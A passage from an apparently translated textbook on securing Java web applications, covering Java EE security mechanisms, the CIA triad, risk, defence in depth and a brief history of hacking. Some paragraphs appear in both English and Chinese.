Web 应用程序中还有许多其他 Java 技术，具体取决于企业的需求和应用程序的复杂性。它们包括以下内容：

- Java 数据库连接 (JDBC)：Java 数据库连接 API 允许 Web 和企业 Java 应用程序访问关系数据库并执行通常的创建、读取、更新和删除 (CRUD) 操作。
- Java XML 处理 API (JAXP)：Java 企业版技术的这些 API 允许解析和处理基于文本的 XML 文档。
- 企业 JavaBeans (EJB) 和 Java 持久性 API (JPA)：EJB 是服务器端面向业务的组件，有助于管理业务逻辑甚至数据访问功能。
- J2EE 连接器架构 (JCA)：工具供应商和系统集成商使用 JCA 创建资源适配器，这些适配器支持访问企业信息系统，并可以插入到任何基于企业 Java 的产品中。
- Java 身份验证和授权服务 (JAAS)：JAAS 为基于 Java 的 Web 应用程序提供了一种手段，用于验证和授权特定用户或用户组以访问应用程序及其相关资源。
- Java XML 注册表 API (JAXR)：Java EE 技术的 JAXR 技术允许通过 Web 访问公共和/或私有业务注册表。
- Java XML 绑定架构 (JAXB)：Java EE 技术的 JAXB 技术提供了一种方便的方法，将 XML 架构绑定到 Java Web 应用程序中的表示形式。
- Java 事务 API (JTA)：JTA 为使用企业 Java 创建的 Web 和企业应用程序中划定事务提供了标准接口。

### 1.4 Java Web 应用程序安全

Web 应用程序包含许多用户可以访问的信息和资源。这些资源位于服务器端，并且经常在未受保护的开放网络（例如 Internet）上传输。在这种情况下，所有访问此信息和资源的 Web 应用程序都需要安全性来使用信息和资源。Java 平台企业版技术通过容器-组件关系，提供了一种非常简单优雅的方式来开发、部署和管理企业应用程序的生命周期。容器由容器（或服务器）提供程序创建，并由 Java EE 技术的服务提供程序接口 (SPI) 管理。开发人员使用 Java EE API，以特定方式创建、排列和组织组件，形成 Web 或企业应用程序，并将其部署在容器中。这使容器能够以优雅的方式处理 Web 应用程序生命周期。因此，保护 Web 应用程序归结为保护容器和组件。Java Web 应用程序安全性的实现方式在保护容器中进行了概括讨论。可以通过以下方式为 Web 应用程序实现 Java Web 安全性服务：

- 元数据注解用于指定 Web 应用程序 Java 类文件中的安全信息。当应用程序部署到 Web 上时，此信息可以由 Java Web 应用程序的应用程序部署描述符使用或覆盖。
- Web 应用程序的声明式安全性由部署描述符提供。声明式安全性在部署描述符中表达应用程序的安全结构，包括安全角色、访问控制和身份验证要求。这些部署描述符位于应用程序之外，不是 Web 应用程序本身的一部分。部署描述符中明确指定的任何值都会覆盖编码到应用程序中的新 Java 语言注解功能中指定的任何值。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_42_0.png)

### 图 1.6 Java Web 应用程序请求处理。

- 编程式安全性是嵌入在 Java 应用程序中的安全性，用于在执行控制语句期间做出安全决策。当仅声明式安全性不足以表达应用程序的安全模型时，编程式安全性很有用。

在 Java Web 应用程序中，Web 组件为 Web 服务器提供动态扩展功能。Web 组件是 Web 组件和企业组件（例如 Java servlet、JSP 页面、JSF 页面或 Web 服务端点）的组合。Web 客户端与 Web 应用程序之间的交互在图 1.6 中有所说明。

诸如 servlet、JSP 等 Web 组件由名为 Web 容器的运行时平台的服务支持。Web 容器为所有这些组件提供请求分发、安全性、并发性和生命周期管理等服务。

Web 应用程序安全性的某些方面可以在应用程序安装或部署期间配置到 Web 容器中。注解和/或部署描述符用于向 Web 应用程序部署人员传达有关安全性和应用程序其他方面的信息。在注解或部署描述符中指定安全性和其他相关信息有助于部署人员为 Web 应用程序设置适当的安全策略。部署描述符会覆盖使用新 Java 语言注解功能明确指定的任何值。有关 Java Web 应用程序安全性的详细处理在第 3 部分中详细讨论。

### 1.5 总结

计算机和信息技术历史上的不同时代标志着技术创新的重要里程碑——大型机、小型机、台式机和移动系统。作为演进的一部分，Internet 和万维网的演进



计算机和通信，已改变了当今商业世界中交易的方式。Web 应用程序正被企业、政府、研究机构、学者甚至军队以非常重要的方式用于使用互联网和万维网作为骨干进行业务交易。虽然创建这些 Web 应用程序有多种选择，但 Java 已成为单一最大的编程环境——得益于通过 Java 社区流程，全球各行业的贡献。Java 出于许多重要原因成为许多人的自然选择。最重要的是，Java 平台，企业版提供了多种方式来保护用于严肃业务交易的 Web 应用程序。

## 第 2 章

## 信息安全介绍

本章介绍信息安全，并说明信息安全对全球个人和组织的必要性。随后，我们将深入探讨一些对理解安全概念和实践至关重要的基本安全概念，这些概念将在我们保护 Java Web 应用程序的整个过程中得到探讨。本章还描述了一些塑造了世界和 IT 安全的安全事件和攻击。同样重要的是要了解围绕安全的许多神话。我们将讨论一些常见的安全神话，并探讨这些神话背后的实际情况。

### 2.1 信息安全：当务之急

#### 2.1.1 信息安全的必要性

安全是当今世界的关键要求之一。政府、组织和个人都认为安全是顺利运营的关键方面。即使是个人也有很大的安全需求。所有个人都希望确保他们的银行账户、信用卡和身份保持安全，远离被盗用和滥用的任何危险。商业组织有更大的安全需求。组织绝不希望其客户信息或其他敏感数据落入竞争对手手中，或面临企业间谍活动的风险。不用说，信息安全对军事和国防组织至关重要。他们在最糟糕的噩梦中也绝不希望看到流氓国家获取关键国防机密。

对所有实体来说，风险都非常高。如果有人发现存了25多年的钱瞬间没了怎么办？如果一个组织因为客户信息落入竞争对手手中而失去客户怎么办？如果恐怖分子因为能够访问包含国防机密的系统而轰炸一个国家怎么办？这些情况非常真实且非常令人生畏。

显然，对信息安全的需求日益增长。让我们探讨安全需求增长的原因。一些关键原因如下：

- 互联网
- 黑客及其支持者
- 数字化
- 法律和合规要求

##### 2.1.1.1 互联网

如前一章所探讨的，人们可以清楚地理解为什么当今对安全的需求很大，并且随着时间的推移可能会更大。我们的生活围绕互联网展开，越来越多的人在日常生活中采用依赖互联网的技术。来自个人和企业的海量数据分布在世界各地的服务器和数据库中。这些信息对外部的黑客和恶意分子非常有用，因为他们可以利用此类信息实施各种网络犯罪，例如卡片欺诈、身份盗窃、金融盗窃和其他邪恶活动。

互联网成为信息安全需求增长的重要因素的另一个原因是意识。互联网被视为一种信息民主，导致任何寻找信息的人都能极其轻松地获取信息。这非常有益，因为它促进了知识交流和访问来自世界各地的多样化信息，但这也导致了另一种类型的知识交流。黑客工具和黑客教程对任何在搜索引擎上进行简单搜索查询的人都很容易获得。这样的黑客被称为脚本小子，因为他们没有进行复杂黑客攻击的技术专长，但拥有脚本、工具和基本知识来制造一些混乱。例如，2008年奥巴马竞选美国总统期间，他的网站被黑了。对他网站的任何请求都会自动重定向到他对手的网站。攻击者是一个脚本小子，他利用一些编写糟糕的代码和一些简单的代码进行了攻击，这些代码可以很容易地从互联网上获得。目前，全球只有约9%的人可以使用互联网；随着互联网在21世纪变得无处不在，我们可能会看到更多用户从互联网的力量中受益，但我们也会看到更多用户面临来自这些来源的大量威胁。图2.1是YouTube的截图，其中一个跨站点脚本攻击被制作成视频并发布在网站上供人们观看。

##### 2.1.1.2 黑客及其支持者

"黑客攻击"一词今天通常用于指涉网络犯罪活动。最初的黑客是MIT的人，当时"黑客攻击"一词有完全不同的含义。它主要指出于好奇心、为了了解操作系统和当时初具雏形的网络空间领域而进行的活动。黑客以自己巧妙的入侵系统方式为荣，并因此声名狼藉，他们基本上一直坚持这样做。

如今，出现了一个更令人不安的趋势，即黑客主要出于经济利益的动机。研究表明，黑客正在入侵系统以窃取有价值的个人和财务信息，例如银行和信用卡信息。更令人不安的是，许多黑客拥有大型犯罪和恐怖组织的支持，并利用这些信息

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_47_0.png)

图 2.1 YouTube上可用的黑客视频。

为其邪恶目的。正如您所看到，这给安全事件和泄露增添了丑陋的维度，并使信息安全变得必要。

##### 2.1.1.3 数字化

数字化是将纸质文档转换为计算机文档和格式的过程。组织已将手动记录替换为计算机记录，以便于方便以及许多其他相关好处。数字化是互联网革命的结果。今天，越来越多的组织正在数字化其业务文档、知识产权和商业秘密。这样做是为了便于分发和访问，但全球网络犯罪分子已经认识到这一事实，他们将精力集中在非法获取这些敏感信息上。数字化也已成为信息安全需求的关键因素之一。

##### 2.1.1.4 法律和合规要求

法律和合同要求迫使组织推动信息安全。这是因为法律和合同要求强制性地施加某些条款和规定，要求采取强有力的信息安全实践。例如，鉴于美国发生的多起会计和金融丑闻，出台了萨班斯-奥克斯利法案。萨班斯-奥克斯利法案，通常称为SOX，是美国通过的一项立法，旨在为上市美国公司编制的财务报表引入更多的问责制和准确性。SOX主张为系统和应用程序实施多项安全措施，这些措施会影响财务报表的编制。这通常会将任何涉及实体财务信息的IT系统纳入范围。

鉴于多起重大安全事件，导致数十亿美元的持卡人信息被泄露，因此出台了PCI标准。PCI-DSS或支付卡行业数据安全标准是由支付品牌Visa、MasterCard、American Express、JCB和Discover发起的一项行业范围的倡议，旨在促进强大的信息


涉及信用卡/借记卡信息的实体的安全实践。它是一项重要的安全合规标准，适用于存储、处理或传输持卡人信息的实体。商家、处理器、第三方服务提供商（如软件开发商）和业务流程外包公司等实体都在 PCI 合规的范围之内。

其他各种法律要求和安全合规标准包括 SB1386（加州政府推出的《数据隐私法》）、GLBA（《格拉姆-里奇-布莱利法案》，适用于金融监管）以及 HIPAA（《健康保险可携性和责任法案》，要求保护健康保险信息）。

#### 2.1.2 安全动力

在前一节中，我们探讨了安全的必要性。在本节中，我们将深入探讨推动个人和组织建立强大信息安全实践的因素。信息安全的必要性与信息安全的动机之间存在细微差别。动机是一种更开明的状态，即组织/个人理解信息安全的重要性，并受几个因素驱动来发展和维护信息安全实践。现在让我们探讨是什么真正驱动个人和组织非常重视信息安全。其中一些因素如下：

- 声誉
- 业务价值
- 财务影响
- 法律与合规

##### 2.1.2.1 声誉

声誉是全世界一流组织的主要动机。当今的组织背负着巨大的商誉和声誉，这些是通过多年与客户、供应商和其他利益相关者的关系建立起来的。他们意识到，任何将其置于不利地位的不良事件都会对其声誉和品牌价值造成严重打击。例如，让我们考虑一位一直在附近某家银行进行所有银行业务的个人。假设该银行遭遇了安全漏洞，银行内几个账户的资金被盗。该个人还会信任这家银行来保管他的资金安全吗？他可能不会。他会提走大部分或全部资金，并将其存入另一家更有信誉的银行。该银行会失去几位客户，因为他们会分享他的担忧，银行将遭受重大的财务和声誉损失。维护组织的声誉是组织在内部及其合作伙伴和客户中纳入强大信息安全实践的首要动机。

##### 2.1.2.2 业务价值

当今世界变化迅速且具有动态性。商业世界更是如此，因为从事业务的组织竞争激烈。新竞争对手每天都在涌现，一个不随时代变化而适应的实体将面临灭亡。组织不断尝试向客户和潜在客户展示其独特销售主张（通常称为 USPs），并强调其作为市场领导者的地位。

安全是全世界客户当前的迫切需求。客户最终会共享数据和应用程序，甚至允许其合作伙伴连接到其网络以开展业务。由于与合作伙伴高度互联，客户意识到信息可能会被合作伙伴或合作伙伴的员工泄露、窃取、修改甚至删除。让我们考虑一个简单的场景。合作伙伴访问客户的文件服务器，为客户执行一些活动并处理一些数据。如果合作伙伴的计算机中有病毒或蠕虫，它会感染服务器，并随之在客户的网络中传播。这可能会导致客户系统中遭受重大财务损失和未经授权的信息披露。在这种情况下，供应商的业务价值动机是强大的信息安全实践。如果合作伙伴拥有明确建立且强大的信息安全实践，可以向潜在客户或客户展示。客户会发现，由于合作伙伴采用了信息安全实践，他们可以信任该实体处理自己的数据。这为合作伙伴带来了更大的业务价值。

##### 2.1.2.3 财务影响

财务影响不容忽视，它是健全信息安全实践的动机之一。世界正在向对全天候交付商品和服务的依赖方向发展。服务和商品交付中的重大问题可能对当今竞争世界中从事业务的组织产生灾难性影响。例如，如果电子商务网站遭到入侵，客户详细信息和信用卡信息被盗，且网站瘫痪数小时，该组织将遭受严重的财务影响。不仅组织的声誉受到严重影响，而且网站瘫痪意味着组织正在失去原本如果网站正常运营本可获得的宝贵业务机会。这对网站的收入产生严重影响。除此之外，信用卡发行银行还会因信用卡信息泄露而对电子商务商家处以罚款，更不用说消费者因数据泄露而提起的一连串愤怒诉讼了。审视这些影响，人们会认为，如果一开始就拥有强大的信息安全实践，本可防止所有这些事件和结果。这将减轻或，在最坏的情况下，最大限度地减少事件的影响。因此，财务影响的动机是一个强大的动机。

##### 2.1.2.4 法律与合规

近年来，出台了多项法律法规和行业驱动的标准，行业内的组织必须强制遵守这些法规和标准才能开展业务。例如，《萨班斯-奥克斯利法案》是美国所有上市公司都必须遵守的一项立法。不遵守 SOX 将导致罚款，以及公司高级官员和高管面临民事甚至刑事后果。SOX 是在安然和世通丑闻之后制定的。在合规方面，PCI 是支付卡行业的一项倡议，任何存储、处理或传输持卡人信息的实体都必须符合 PCI-DSS 标准。PCI 适用于商家、银行以及信用卡处理器等服务提供商和其他与持卡人数据共享的服务提供商。由于 CardSystems 泄露事件和 TJ Maxx 泄露事件，PCI 也获得了关注，这些事件唤醒了沉睡中的支付卡行业。虽然 PCI 不是一项立法，但它由 Visa、MasterCard、JCB、American Express 和 Discover 等支付品牌推动，这些品牌会处以罚款和其他限制，例如提高交易费用，在某些情况下，不合规实体甚至面临与支付品牌业务中断的风险。对于信用卡处理器和商家等某些实体来说，不遵守 PCI-DSS 将导致其无法开展任何业务。由此可见，立法和合规是严肃的动机。

### 2.2 一些基本安全概念

#### 2.2.1 安全支柱——CIA 三元组

我们已经讨论了信息安全的重要性及其在当今世界日益增长的需求。我们也探讨了构建强大信息安全实践的动机，但在继续深入之前，我们需要了解一些基本但重要的安全概念。这些概念构成了我们理解更详细、更复杂的信息安全概念和实施的基础。这些概念看似简单，但人们会对这些基础的误解和误读感到惊讶，这会导致灾难性的安全实施和薄弱的安全计划。CIA 三元组是信息安全的基本重要方面之一。CIA 三元组与美国隐蔽情报数据无关，而是指机密性、完整性和可用性三元组。这些是信息安全的三大支柱。让我们简要探讨每个方面。

##### 2.2.1.1 机密性

国际标准化组织（ISO）将机密性定义为确保信息仅可供授权人员访问。这是一个通常用于表达特定主题保密性的术语。机密性是一种属性，强调需要对静态数据（存储时的数据）、处理中的数据或传输中的数据保持保密。对于军事组织来说，确保军事和国防数据的保密性至关重要。如果关于秘密军事基地的数据被泄露，并且该信息被恐怖组织利用，那么机密性泄露的后果将是灾难性的。机密性的需求最近得到了体现，当时一份包含美国核设施机密信息的文件被意外发布在互联网上。该文件包含了核武器燃料储备位置的信息。这是一个典型的无意失误示例，可能导致严重后果。任何导致此类信息未经授权披露的行为都被视为安全漏洞。

强大的信息安全实践必须强调保持敏感信息保密的必要性。机密性包括确保未经授权的用户无法访问包含敏感信息的系统。加密是维护信息机密性的一种流行技术。加密是通过将数据传递给加密算法并使用密钥来使数据不可读的做法。授权个人使用密钥来解密数据并以其原始形式查看。当我们讨论 Web 应用程序的数据保护技术时，将更详细地讨论此事项。




##### 2.2.1.2 完整性

完整性可以定义为确保数据或信息未以未经授权的方式被篡改或破坏的属性。完整性是一项原则，强调数据在存储、处理或传输时，不得被未经授权的实体修改或销毁。例如，Bob 给 Scott 发送一封电子邮件，确认他将以 3000 美元购买 Scott 的汽车。Andrew 也对 Scott 的汽车感兴趣，且不希望 Bob 购买，因此他拦截了该消息，并将金额改为 2000 美元，随后他本人又给 Scott 发送一封电子邮件，接受以 3000 美元购买汽车的报价。Scott 自然会把汽车卖给 Andrew，因为 Andrew 出价更高。在这个例子中，我们可以清楚地看到，Andrew 将 Bob 原始的 3000 美元数字改为 2000 美元的行为已经破坏了消息的完整性。Bob 原始消息的完整性已被破坏。虽然这是一个简单的例子，但完整性被破坏的后果可能相当严重。完整性对金融机构至关重要，因为交易中的金额构成了它们的底线。对此类信息的主要担忧是信息的未经授权的修改。未经授权的修改会导致完整性被破坏，进而导致安全性被破坏。可以通过应用控制措施（例如为数据和文件生成哈希值）来维护完整性。哈希是指将数据通过某个哈希算法处理，生成一串随机的字母数字字符，这称为 *消息摘要*。将对比此消息摘要，如果消息摘要相同，则显然文件未被修改。但是，如果生成的摘要不同，则表明文件已被修改。我们将在第 8 章中详细讨论哈希及其他数据完整性概念。

##### 2.2.1.3 可用性

可用性是指在需要时能够访问的品质或能力。可用性主张系统或资源应供该系统或资源的授权用户使用。例如，一家在线电子商务机构会部署一个网站，让客户通过下单购买商店中可用的商品。如果电子商务网站因某种原因不可用，商家可能会因停机而损失收入。有多种威胁和漏洞会导致系统无法供合法用户使用。也可能出现黑客攻击系统，使其对合法用户不可用，但对非法用户可用的情况。

在理解 CIA 三元组时，必须掌握的一个重要概念是：安全级别必须根据要求进行平衡。在国防环境中，主要关注点往往是确保机密性，确保秘密或机密信息不会以未经授权的方式泄露。在这种情况下，可用性会被置于次要地位，因为高度的机密性需要降低可用性。这里需要重点关注的是，尽管信息的可用性和完整性很重要，但机密性被列为需要更高优先级的项目。安全性需要优先级排序。在某些情况下，可用性可能优先于机密性和完整性，反之亦然。为任何安全计划找到合适的平衡点至关重要。

#### 2.2.2 风险入门

风险是我们将要处理的安全最重要的方面之一。安全完全基于风险的概念。风险无处不在，存在于我们的日常生活中。我们都使用“风险”一词来表达对可能导致安全问题或事件的事物的担忧。我们不会在国外的网吧接受银行账户，因为那里的网吧系统可能安装了恶意代码和键盘记录器，这些可能会捕获用户名、密码和其他敏感数据。我们也不会在没有 SSL（安全套接层）的网站上购物，因为这些信息在通过互联网发送时是未加密的。风险到底包含什么？在理解风险之前，让我们深入探讨以下两个重要概念：漏洞和威胁。

##### 2.2.2.1 漏洞

漏洞可以定义为缺乏防护措施而导致可能被利用的弱点。漏洞可能源于硬件、软件或流程的设计、实现和配置。例如，如果房子的主门没有配备锁定机制（或未锁定），任何人都可以进入房子并偷走里面的所有贵重物品。房子主门缺乏锁定机制（或未锁定）是一个漏洞，因为缺乏防护措施，这会导致弱点，小偷可能会利用该弱点。

##### 2.2.2.2 威胁

威胁可以定义为任何可以识别漏洞并可能利用它的事物。威胁可能有多种类型。威胁可能是人为行为、停电，甚至是地震或海啸等自然灾害——例如，如果房子的主门没有配备锁定机制（或未锁定）。在这种情况下，威胁是小偷，他识别了漏洞（即主门缺乏锁或未锁定）并利用了它（窃贼将能够从房子里偷走主人的所有财物）。

让我们通过日常生活中的一个可能场景来探讨漏洞和威胁之间的关系。一名女性在一座外国城市完成购物后，正步行返回酒店。她发现自己处于城市的一个陌生区域。街上行人稀少。有些阴暗的小巷，小巷里有一些看似喝醉的人。她在这个城市不认识任何人。她随身携带大量现金和一些购物袋。在你觉得这是恐怖故事的叙述之前，让我们来探讨漏洞和威胁。

漏洞如下：

- 该女性身处一座外国城市的一个看似可疑的城区。
- 她在该城市不认识任何人。
- 她在一个看似不安全的区域携带现金和购物袋。

威胁如下：

- 该女性可能会被看到她购物袋的人抢劫。
- 街上有人可能会攻击她。

##### 2.2.2.3 风险

让我们现在来探讨风险的概念。风险是威胁利用漏洞的可能性。可以清楚地看到，风险是威胁和漏洞的乘积。如果没有其中任何一个，就不会有风险。为了更好地理解这一点，让我们看看同一个例子，但故事有个转折：该女性不在外国城市，而是在她的家乡，她对家乡了如指掌。她是一名训练有素的空手道专家，手提包里带着一罐辣椒喷雾。为了给故事再添一个转折，假设现在是早晨，同一条阴暗的街道现在人来人往。这个等式如何变化？

首先，该女性不再脆弱，或者说不再那么脆弱。攻击者真正对她或她的财物造成伤害的可能性大大降低。这并不意味着在这种情况下威胁就会消失。总是存在有人偷走她的手提包或购物袋并攻击她的威胁，但她不再脆弱。由于上述因素，她的脆弱性大大降低。这个概念深刻阐明了风险最基本、最原始的概念：

风险 = 威胁 × 漏洞

我们对风险的理解远未完备。我们只是初步了解了风险及其基本组成部分。风险还由其他一些要素组成，例如影响。这一概念对于我们理解风险也至关重要。我们还需要放大镜来探讨威胁和漏洞，并详细探讨这些概念领域中的每一个。

#### 2.2.3 防御纵深

防御纵深是一种军事策略，也称为深度防御。在信息安全领域，防御纵深是分层安全的隐喻。防御纵深背后的理念是通过在关键信息或信息资产周围部署多层安全措施来防止攻击发生。与只有一层防御（用悲观的话说，就是所谓的单点故障）不同，防御纵深依赖于这样一个概念：攻击往往会失去其杀伤力，或者在攻击发生时可能被不同的安全层检测到，从而能够使用检测控制来缓解攻击。这些层可能因实现方式而异，也可能因所涉及信息的敏感程度而异。我们将通过一个示例来探讨防御纵深。（参见图 2.2。）

##### 2.2.3.1 网络安全

防火墙是访问控制设备，用于控制其保护的网络的进出流量。防火墙检查网络流量，检查为防火墙配置的规则库，然后才允许流量流入或流出网络。防火墙规则可以由组织的安全部门或网络管理部门配置，用于允许和丢弃网络流量。当今的防火墙在设备中内置了智能，还提供其他安全功能，例如内容过滤、入侵检测/防御和虚拟专用网络功能。

入侵检测系统（IDS）是一种设备，用于检查进出网络的每一个数据包，并将其与内置攻击类型数据库进行关联。当 IDS 发现与其内置攻击签名匹配的网络流量时，会向组织的信息安全人员或相关部门发出警报，表明可能正在发生攻击。入侵防御系统（IPS）比 IDS 更进一步。IPS 也会检查数据包，并将其与已知攻击数据库或被视为正常网络流量的内容进行关联；但是，当它发现流量时，它不仅会生成警报



![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_54_0.png)

图 2.2 防御纵深概念图。

但也会阻止流量进入网络，从而保护网络。当今的多种防火墙都配备了IPS功能。这些是针对边界的一些控制措施。

我们已部署技术来防范来自互联网的恶意流量，但组织如何保护敏感内部网络区域免受其余内部网络的威胁，而其余内部网络无需访问该敏感网络区域？可以实施诸如使用防火墙或带有虚拟局域网的三层交换机进行网络分段等附加控制措施，将网络划分为不同的区域。敏感网络区域可能位于一个区域，另一个区域可能是组织的服务器，而另一段可能是组织网络的其余部分，该部分无法访问敏感网络区域。

##### 2.2.3.2 主机安全

组织用户使用互联网进行工作。他们使用电子邮件，一些移动用户也使用笔记本电脑工作。我们如何防范这一点？对有权访问互联网的用户进行内容过滤可能是解决方案之一。为所有台式机和笔记本电脑配备防病毒和反间谍软件是另一种解决方案。这可以防范通过互联网和电子邮件传播的病毒和蠕虫。但未更新的防病毒解决方案还有用吗？必须建立流程，每天更新防病毒、反间谍和恶意软件特征码。组织中的所有台式机和笔记本电脑必须定期扫描病毒和其他恶意软件，并在发生病毒爆发时采取行动。

A Layer 3 switch is a high-performance device for network routing. It is different from an ordinary network switch (Layer 2 switch) in that it works on the third layer of the OSI Model, which is the network layer. This provides the Layer 3 switch all the functionality of the router including some packet filtering and network segmentation capability.

三层交换机是一种用于网络路由的高性能设备。它与普通网络交换机（二层交换机）不同，因为它在OSI模型的第三层（即网络层）工作。这使三层交换机具备路由器的所有功能，包括一些数据包过滤和网络分段能力。

Virtual LANs have been designed to provide segmentation services generally provided by routers in a LAN environment. Multiple subnets and networks may be configured on the routers or the Layer 3 switch to provide network segmentation as if it were on physically separate LANs.

虚拟局域网旨在提供通常由路由器在局域网环境中提供的分段服务。可以在路由器或三层交换机上配置多个子网和网络，以提供网络分段，仿佛它们位于物理上分离的局域网上一样。

Operating systems have several vulnerabilities. There are several exploits against these vulnerabilities: How do we protect against that? Good question. The answer is in another layer of defense-in-depth: the operating system layer. Processes must be in place to ensure that the operating systems deployed in the organization are hardened as per industry best practices and guidelines. Unnecessary and nonsecure services must be disabled. Additional controls such as host-based firewalls, which are firewalls for the servers and workstations, will protect the systems from malicious traffic over the Internet. These applications also prevent the execution of suspect applications. These solutions have morphed into the host-based intrusion prevention systems, which are equipped with attack signatures very similar to those of the network IPS devices. These applications also constantly scan the system logs for any anomalous activity and throw alerts for the same. Host-based IPS also provide additional functionality like file integrity monitoring. These applications maintain a hash value of the sensitive files in the hard disk and compare it periodically. If the hash value has been changed, it generates an alert for the administrator to look into it.

操作系统存在多个漏洞。针对这些漏洞存在多种攻击利用方式：我们如何防范这一点？好问题。答案在于防御纵深的另一层：操作系统层。必须建立流程，确保组织中部署的操作系统按照行业最佳实践和指南进行加固。必须禁用不必要且不安全的服务。诸如基于主机的防火墙（即服务器和工作站的防火墙）等附加控制措施，将保护系统免受互联网上恶意流量的侵害。这些应用程序还可防止可疑应用程序的执行。这些解决方案已演变为基于主机的入侵防御系统，其配备的攻击特征码与网络IPS设备的特征码非常相似。这些应用程序还会不断扫描系统日志以查找任何异常活动，并为此发出警报。基于主机的IPS还提供文件完整性监控等附加功能。这些应用程序维护硬盘中敏感文件的哈希值并定期进行比较。如果哈希值发生更改，它会为管理员生成警报以供调查。

##### 2.2.3.3 应用程序安全

我们的Web应用程序和数据库也极其重要。我们一直在听到所有这些Web应用程序攻击，它们对多个组织造成了严重破坏。我们如何防范所有这些？嗯，这就是本书的主要目标。Web应用程序安全有不同的方面，一方面是开发安全的Web应用程序，另一方面是配置。虽然我们将简要讨论Web应用程序基础设施（如Web服务器、应用服务器和数据库）的配置和管理的一些方面，但我们的主要重点将放在安全Java Web应用程序的开发方面。

##### 2.2.3.4 物理安全

我们探讨了网络边界，但物理安全呢？物理安全涉及环境控制，确保未经授权的人员无法进入某个地点或设施。物理安全是任何组织的重要考量因素。如果我们费尽心思保护您的应用程序，却有人轻易闯入数据中心并带走一台服务器，那将是不幸的。组织必须拥有物理控制措施，例如前台保安，确保不是任何人都能进入设施。如果有人冒充合法访客，保安却放行，该怎么办？应采取措施，确保建立类似物理访问控制系统，仅允许持有适当访问卡或等效凭证的人进入设施。必须建立流程，确保访客首先报到接待区，由接待员核实其身份，然后由组织员工陪同进入设施。访客必须在登记簿上签名，注明姓名、所代表的组织、日期和时间，以及可能携带进入设施的任何物品。访客必须申报任何禁止物品，例如相机或USB闪存盘。敏感区域可能会被摄像头监控。像数据中心这样的敏感区域可能配备摄像头以及指纹阅读器或其他生物识别设备等其他措施。

The concept of defense-in-depth is also highlighted in Figure 2.3.

防御纵深的概念在图2.3中也有突出说明。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_56_0.png)

Figure 2.3 Network diagram elucidating defense-in-depth.

图 2.3 阐释防御纵深的网络图。

### 2.3 互联网安全事件及其演变

计算机化的兴起为世界带来了多种多样的好处和意想不到的效率，但也带来了一系列安全事件。网络和互联网的到来开启了连接和信息交换的时代。世界正在转向一个名为互联网的新维度。每个人都开始在互联网上生活——从通信、购物、银行业务到与朋友保持联系，甚至在线结婚。（Second Life是一个虚拟世界，允许人们在线创建虚拟形象并过上在线生活。Second Life最近还经历了Second Life上第一对已婚夫妇的离婚。说说虚拟现实！！）随着世界转向在线维度，人们开始在互联网上进行日常活动，某些恶意分子自然会听说这一趋势，并开始在互联网上使用邪恶手段。让我们探讨各种互联网安全威胁的演变。

The term hacking mostly referred to an activity that was done out of curiosity and done to understand computers and the then-nascent area of cyberspace. So, technically the activity, which involves breaking into systems, is actually meant to be cracking, although hacking became a more popular term. Let us now explore the history of hacking by timeline:

黑客一词大多指出于好奇心、为了了解计算机和当时初兴的网络空间领域而进行的活动。因此，从技术上讲，涉及入侵系统的活动实际上应该称为破解，尽管黑客成为了更流行的术语。让我们现在按时间线探讨黑客的历史：

- The 1970s
- The 1980s
- The 1990s
- 2000–present day

- 20世纪70年代
- 20世纪80年代
- 20世纪90年代
- 2000年至今

#### 2.3.1 The 1970s

#### 2.3.1 20世纪70年代

In the 1970s, the concept of phone hacking was in vogue. These hackers were mostly referred to as phreakers. Probably the most famous of all the phreakers was a man named John Draper, who was also known as Cap'n Crunch. He discovered that the toy whistles that came with the cereal Cap'n Crunch could be used to produce the 2600-hertz sound, which could be used to access the AT&T long-distance switching system.

20世纪70年代，电话黑客的概念很流行。这些黑客大多被称为电话骇客。所有电话骇客中最著名的可能是一个名叫John Draper的人，他也被称为Cap'n Crunch。他发现，随Cap'n Crunch谷物附带的玩具口哨可以用来产生2600赫兹的声音，该声音可用于访问AT&T长途交换系统。

#### 2.3.2 The 1980s

#### 2.3.2 20世纪80年代

The 1980s were a great time for the computing industry. It saw the rise of the concept of PC and delivered the power of computing to the common man. Hacking groups came to be sometime in 1980, when hackers shared their tips and tricks, imparting their knowledge using Usenet messages and groups. The first virus came to be in the year 1981 on the Apple II operating system. It was spread on Apple II floppy disks containing the operating system. The 1980s also saw the rise of viruses and worms with the first file virus called the Virdem virus and the famous Morris worm. The Morris worm was probably the first Internet worm. This worm was initially written to gauge the size of the Internet. It exploited the insecure services like Sendmail, Finger, rsh/rhosts and weak passwords; the funny thing is that most of these vulnerabilities still exist on several systems all over the Internet. The Morris worm was responsible for bringing down almost 6000 government and university systems. That was 10% of the systems on the Internet, in those days. Robert Morris (the creator of the Morris worm) was convicted under the newly constituted Computer Fraud and Abuse Act of 1986. Illegally breaking into computer networks was considered a crime under the act.

20世纪80年代是计算机行业的大好时代。它见证了个人电脑概念的兴起，并将计算能力带给了普通人。黑客群体大约在1980年出现，当时黑客通过Usenet消息和群组分享技巧和窍门，传授知识。第一个病毒诞生于1981年的Apple II操作系统。它通过包含操作系统的Apple II软盘传播。20世纪80年代也见证了病毒和蠕虫的兴起，包括第一个文件病毒Virdem病毒和著名的Morris蠕虫。Morris蠕虫可能是第一个互联网蠕虫。该蠕虫最初是为了测量互联网的规模而编写的。它利用了Sendmail、Finger、rsh/rhosts等不安全服务以及弱密码；有趣的是，这些漏洞中的大多数在互联网上的多个系统中仍然存在。Morris蠕虫导致近6000个政府和大学系统瘫痪。在那个年代，这占了互联网上系统的10%。Robert Morris（Morris蠕虫的创建者）根据新制定的1986年《计算机欺诈和滥用法》被定罪。根据该法案，非法入侵计算机网络被视为犯罪。

- The creator of Cap'n Crunch can also be seen in the movie: Pirate of Silicon Valley, which depicts the rise of Steve Jobs (the CEO of Apple) and Bill Gates (the former CEO of Microsoft).

- Cap'n Crunch的创建者也可以在电影《硅谷风云》中看到，该电影描绘了Steve Jobs（Apple的CEO）和Bill Gates（Microsoft的前CEO）的崛起。

- 1 Sendmail is a mail transfer agent, which supports mail delivery and email communication. Sendmail uses protocols like SMTP or ESMTP. Sendmail services running on a server, if not required to be authenticated, are a security vulnerability, as they can result in the propagation of spam as well as an entry point for attackers to gain access to the system.

